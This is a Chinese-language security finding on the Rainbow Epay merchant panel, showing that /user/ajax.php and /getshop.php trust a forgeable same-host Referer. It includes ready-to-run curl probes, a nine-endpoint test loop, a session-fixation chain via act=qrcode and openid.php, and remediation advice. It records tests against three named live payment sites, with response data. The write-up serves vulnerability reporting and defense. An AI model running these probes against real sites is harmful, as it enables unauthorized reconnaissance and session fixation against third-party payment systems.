# 易支付商户端 /user/ajax.php 全 act 仅由可伪造 Referer 门控（+ /getshop.php、openid.php）

## 0. 一句话

商户端 `user/ajax.php` 的**所有 act 共用一个门**：`checkRefererHost()` 只比较 `parse_url(Referer)['host'] === $_SERVER['HTTP_HOST']`。这个门天然可伪造（自填 `Referer: https://<同域>/...`），于是：

- `act=sysinfo` → 零 Cookie 返回约 600B 配置聚合：平台 RSA **public_key**、注册价/充值价、登录开关等；
- `act=qrcode` → 直接下发一个新的 `sid`，配合 `/user/openid.php` 可做会话固定（session fixation）；
- `/getshop.php`（根目录）用同一个门，带同域 Referer 即返回业务 JSON。

**影响上限（必须写明）**：商户 KEY / 私钥 / 订单数据未泄露；`sid` 未升格为登录态（带该 PHPSESSID 访问 `/user/index.php` 仍跳 login）。

## 1. 前置条件

- 目标为彩虹易支付（epay）系 PHP 面板，`/user/ajax.php` 与 `/getshop.php` 可达。
- 零账号 / 零 Cookie / 零 Token。
- 请求头至少带 **同域** `Referer`（+ `Origin` 更稳）；不带 Referer 落到 12B `{"code":403}`。
- `curl --noproxy '*'` 直连（走平台代理会改写响应，是本类目标最常见的假阴性来源）。
- 串行、间隔 ≥2s。

## 2. 门控判定（先证明"门只认 Referer"）

```bash
H='https://<host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# A) 负控·不带 Referer → 200 但 body 仅 12B {"code":403}
curl -sS -k --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/user/ajax.php?act=sysinfo" -H "User-Agent: $UA"

# B) 对照·异域 Referer → 仍 12B {"code":403}
#    ← 决定性一发：证明是 host 字符串比对，不是"有 Referer 就放行"
curl -sS -k --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/user/ajax.php?act=sysinfo" -H "User-Agent: $UA" \
  -H 'Referer: https://example.com/user/login.php'

# C) 正控·伪造同域 Referer（零 Cookie）→ 200 + 配置聚合
curl -sS -k --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/user/ajax.php?act=sysinfo" -H "User-Agent: $UA" \
  -H "Referer: $H/user/login.php" -H "Origin: $H"
```

三发的差异就是本条的核心：**门只是 Referer 字符串比对**，不涉及会话。

### 2.1 放宽点（判定门强度的补充证据）

- 不带 `X-Requested-With: XMLHttpRequest` 仍放行（本族多实例实测）⇒ 门不额外依赖 AJAX 头。
- `Referer` 带 `:443` 端口仍放行 ⇒ `parse_url()['host']` 已剥离端口，端口不参与比对。

## 3. act=sysinfo 泄露内容

约 600~630B JSON，含：

- 平台 RSA 公钥 `public_key`；
- 注册价、充值价（`reg` / `reg_pay` / `reg_pay_price`）等价格配置；
- 登录/注册/找回等开关项（`login_key` / `login_alipay` / `login_qq` / `login_wx` / `reg_invitecode`）。

### 边界（必须写明，别夸大）

- `public_key` / 价格 / 开关在 `login.php`、`reg.php`、`findpwd.php` 等公开页面**本来就已下发**，所以本条的增量是「聚合 + 不设会话门」，不是"拿到密钥"。
- 私钥（`private_key`）/ 商户 KEY / `api_key` **未出现**。
- 定级 medium（若某实例确实只在这里才给出 public_key 或额外开关，可上调）。

## 4. 全 act 两段对照矩阵（证明"全 act 共用一个门"，不是单个 act 漏配）

对下面 9 个 act 各发两发（负控不带 Referer / 正控带同域 Referer）：

```bash
for A in sysinfo qrcode captcha connect login reg findpwd sendcode sendcode2; do
  echo "== $A"
  curl -sS -k --noproxy '*' -o /dev/null -w 'neg %{http_code} %{size_download}B\n' \
    "$H/user/ajax.php?act=$A" -H "User-Agent: $UA"
  curl -sS -k --noproxy '*' -o /dev/null -w 'pos %{http_code} %{size_download}B\n' \
    "$H/user/ajax.php?act=$A" -H "User-Agent: $UA" \
    -H "Referer: $H/user/login.php" -H "Origin: $H"
  sleep 2
done
```

判据：**负控全部 12B `{"code":403}`，正控全部翻转为业务 JSON**。参考体积（pay.bei-bei.shop 实测）：sysinfo 628B / qrcode 107B / captcha 131B / connect 27B `{"code":-1,"msg":"no type"}` / login,reg,findpwd 47B `{"code":-1,"msg":"请确保各项不能为空"}` / sendcode,sendcode2 38B `{"code":-1,"msg":"验证加载失败"}`。

> 体积随实例/版本浮动，**判据是"403 → 业务 JSON 的翻转"**，不是固定字节数。

## 5. act=qrcode → sid 下发 + 会话固定

```bash
# ① 未认证请求获得一个服务端背书的 sid
curl -sS -k --noproxy '*' "$H/user/ajax.php?act=qrcode" -H "User-Agent: $UA" \
  -H "Referer: $H/user/login.php" -H "Origin: $H"
# → 200 {"code":0,"msg":"succ","url":"$H/user/openid.php?sid=<SID>"}

# ② 服务端把外部传入的 sid 原样写为会话 ID
curl -sS -k --noproxy '*' -D hdr.txt "$H/user/openid.php?sid=<SID>" -H "User-Agent: $UA"
# → 响应头 set-cookie: PHPSESSID=<SID>; path=/
#   ⇒ 服务端接受**任意**外部 sid，会话固定成立
```

**结论边界**：固定会话并未被当作登录态。带该 `PHPSESSID` 访问 `/user/index.php`、`/user/order.php`、`/user/settle.php` 均 200/1188B，正文为 `window.location.href='./login.php';`（`/user/account.php` 404）。要升级成账号接管，必须再叠加一次"受害者用该 sid 完成登录且服务端不轮换 session"的实证。

## 6. /getshop.php：同一个门，但不构成订单 oracle

```bash
# 无 Referer → 12B {"code":403}
curl -sS -k --noproxy '*' "$H/getshop.php?type=alipay&trade_no=<TN>" -H "User-Agent: $UA"
# 同域 Referer → 业务 JSON
curl -sS -k --noproxy '*' "$H/getshop.php?type=alipay&trade_no=<TN>" -H "User-Agent: $UA" \
  -H "Referer: $H/user/login.php"
# → 200 {"code":-1,"msg":"未付款"}
# 空 trade_no → {"code":-2,"msg":"No trade_no!"}
```

**证否要点**：不存在 / 任意 / 自建单的 `trade_no` 与 `payNo` 返回**完全相同**的「未付款」，不区分订单存在性 ⇒ 未形成可用的订单状态 oracle。写报告时别把它当"任意订单查询"。

## 7. 实例记录（跨域同源判定）

| 实例 | 目标 | 关键证据 |
|---|---|---|
| A | pay.ai-airdrop.com | 负控 12B 403 / 异域仍 403 / 同域 ~600B 配置聚合；9 act 全翻转；qrcode→sid→PHPSESSID 固定（未升格） |
| B | pay.bei-bei.shop | 同法 628B；9 act 矩阵 628/107/131/27/47/47/47/38/38B；会话固定实证 |
| C（本轮） | **pay.bei-bei.com** | 零 Cookie：无 Referer 200/12B `{"code":403}` → 加同域 Referer 200/**628B** `{"code":0,"data":{"sitename":"聚合支付平台","public_key":"MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A...","reg":true,"reg_pay":true,"reg_pay_price":"5","reg_invitecode":false,"login_alipay":false,"login_qq":false,"login_wx":false,"login_key":true}}` |

**跨域同源判据**：同一请求在 `.com` 与 `.shop` 各返回 628B，两次响应 **diff 无差异**（同一 public_key、同一 reg_pay_price）⇒ 两域名是同一套 epay 代码、同一 install；结合"`.com` 建单得到的 billId 可在 `.shop` 按单号读出同额订单"这一事实，确证两域共用同一订单库。

## 8. 阴性对照清单（缺一发结论就不成立）

1. 不带 Referer 必须只有 `{"code":403}`（12B）。
2. **异域 Referer** 必须仍 403 —— 证明是 host 比对而非"有 Referer 就放行"。
3. `act=sysinfo` 响应里若出现 `private_key` / 商户 `key`，那是更严重的问题，需单独取证。
4. 固定 sid 后必须实测 `/user/index.php` 是否仍跳 login，否则不能写"后台拿下"。

## 9. 失败时的常见原因

1. **Referer 协议/端口/host 大小写与站点不一致**：`parse_url()['host']` 与 `HTTP_HOST` 不等即 403（注意：`:443` 本身会被剥离，不影响）。
2. **Referer 用了异域**（如从别的站点复制来的 `https://target.com`）却打 `www.target.com`：host 不等。
3. **走平台代理**：响应被改写，可能永远看到 12B `{"code":403}`，误判"门很严"。
4. **把 12B 的 403 当成"端点不存在"**：它恰恰证明端点存在并进了门控分支（404 才是端点不存在）。
5. **把 public_key 当成"密钥泄露"**：公钥本就公开；要说清增量在哪。
6. **`/user/openid.php` 无 sid 参数**时可能报错而非下发 cookie，先确保 sid 非空。

## 10. 处置建议

`checkRefererHost()` 只能作为 CSRF 的第二道辅助，**不能作为鉴权**；`/user/ajax.php` 的每个 act 与 `/getshop.php` 都应在服务端校验登录态与角色；`act=qrcode` 不得向未认证请求签发可复用会话，session_id 必须服务端生成并在登录成功后轮换（防固定）。